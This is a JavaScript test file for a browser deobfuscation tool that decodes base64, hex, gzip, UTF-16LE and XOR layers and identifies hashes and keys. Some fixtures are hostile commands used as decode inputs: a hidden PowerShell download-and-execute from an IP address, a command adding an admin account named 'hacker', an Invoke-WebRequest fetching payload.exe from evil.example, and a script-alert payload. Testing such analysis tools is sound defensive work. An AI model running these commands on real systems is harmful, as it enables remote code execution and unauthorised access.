// The Magic decoder (site/js/magic.js) runs in the browser, but it's plain JavaScript, so it's tested here.
import { test } from "node:test";
import assert from "node:assert/strict";
import { magic, identify, runRecipe, asText, toBytes, describeBytes, OPS } from "../../site/js/magic.js";

const b64 = (s) => Buffer.from(s).toString("base64");
const gz = async (s) => new Uint8Array(await new Response(new Blob([s]).stream().pipeThrough(new CompressionStream("gzip"))).arrayBuffer());
const best = async (x) => (await magic(x))[0];
const chain = (r) => r.chain.map((s) => s.op).join(" > ");

test("single layers decode to the right text", async () => {
  const plain = "powershell -nop -w hidden IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')";
  assert.equal((await best(b64(plain))).text, plain);
  assert.equal((await best(Buffer.from(plain).toString("hex"))).text, plain);
  assert.equal((await best(encodeURIComponent(plain))).text, plain);
  assert.equal((await best("\\x68\\x65\\x6c\\x6c\\x6f\\x20\\x77\\x6f\\x72\\x6c\\x64")).text, "hello world");
  assert.equal((await best("String.fromCharCode(104,101,108,108,111,32,116,104,101,114,101)")).text, "hello there");
  assert.equal((await best("01101000 01100101 01101100 01101100 01101111")).text, "hello");
  assert.equal((await best("Gur cnffjbeq vf frperg naq gur hfre vf nqzva")).text, "The password is secret and the user is admin");
  assert.equal((await best("&lt;script&gt;alert(1)&lt;/script&gt;")).text, "<script>alert(1)</script>");
  assert.equal((await best(".... . .-.. .-.. --- / .-- --- .-. .-.. -..")).text, "HELLO WORLD");
});

test("several layers are peeled in order", async () => {
  const plain = "net user hacker P@ssw0rd /add && net localgroup administrators hacker /add";
  const twice = await best(b64(b64(plain)));
  assert.equal(twice.text, plain); assert.equal(chain(twice), "fromBase64 > fromBase64");
  const zipped = Buffer.from(await gz(plain)).toString("base64");
  const z = await best(zipped);
  assert.equal(z.text, plain); assert.equal(chain(z), "fromBase64 > gunzip");
  const hexb64 = await best(Buffer.from(b64(plain)).toString("hex"));
  assert.equal(hexb64.text, plain);
  // PowerShell -EncodedCommand style: UTF-16LE inside base64.
  const ps = Buffer.from("Invoke-WebRequest http://evil.example/payload.exe -OutFile payload.exe", "utf16le").toString("base64");
  const p = await best(ps); assert.match(p.text, /Invoke-WebRequest/); assert.equal(chain(p), "fromBase64 > utf16le");
  // Reversed base64, a common obfuscation trick.
  const rev = await best([...b64("this is the hidden command for the user")].reverse().join(""));
  assert.equal(rev.text, "this is the hidden command for the user");
});

test("single-byte XOR is found by brute force", async () => {
  const plain = "the admin password for the server is stored in this file";
  const x = Buffer.from(plain).map((c) => c ^ 0x5a);
  const r = await best(x.toString("base64"));
  assert.equal(r.text, plain);
  assert.equal(r.chain.at(-1).op, "xorKey"); assert.equal(r.chain.at(-1).arg, "5a");
});

test("recognises things that aren't encodings", () => {
  const id = (s) => identify(s).map((x) => x.name).join(" | ");
  assert.match(id("5f4dcc3b5aa765d61d8327deb882cf99"), /MD5/);
  assert.match(id("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"), /SHA-256/);
  assert.match(id("$2b$12$" + "a".repeat(53)), /bcrypt/);
  assert.match(id("U2FsdGVkX19vY29tcHV0ZXJzYXJlY29vbA=="), /OpenSSL-encrypted/);
  assert.match(id("AKIA" + "ABCDEFGHIJKLMNOP"), /AWS access key/);
  assert.match(id("S-1-5-21-3623811015-3361044348-30300820-500"), /SID/);
  assert.equal(identify("hello world").length, 0);
  assert.match(describeBytes(new Uint8Array([0x4d, 0x5a, 0x90, 0])), /Windows executable/);
  const rnd = new Uint8Array(256).map((_, i) => (i * 167 + 13) % 256);
  assert.match(describeBytes(rnd), /encrypted/);
});

test("manual recipes run step by step and report the failing step", async () => {
  const r = await runRecipe("hello", [{ op: "toBase64" }, { op: "toHex" }, { op: "fromHex" }, { op: "fromBase64" }]);
  assert.equal(asText(r.bytes), "hello"); assert.ok(r.log.every((x) => x.ok));
  const x = await runRecipe("secret", [{ op: "xorKey", arg: "2a" }, { op: "xorKey", arg: "2a" }]);
  assert.equal(asText(x.bytes), "secret");
  const bad = await runRecipe("not base64!!", [{ op: "fromBase64" }, { op: "toHex" }]);
  assert.equal(bad.log[0].ok, false); assert.equal(bad.log.length, 1);
  const g = await runRecipe("zip me", [{ op: "gzip" }, { op: "gunzip" }]);
  assert.equal(asText(g.bytes), "zip me");
  assert.equal(asText(await OPS.rotN.run(toBytes("abc"), "1")), "bcd");
});

test("plain text isn't 'decoded' into nonsense", async () => {
  const r = await magic("Please review the attached invoice before Friday");
  assert.ok(!r.length || r[0].score < 0.75 || r[0].text === "Please review the attached invoice before Friday");
});
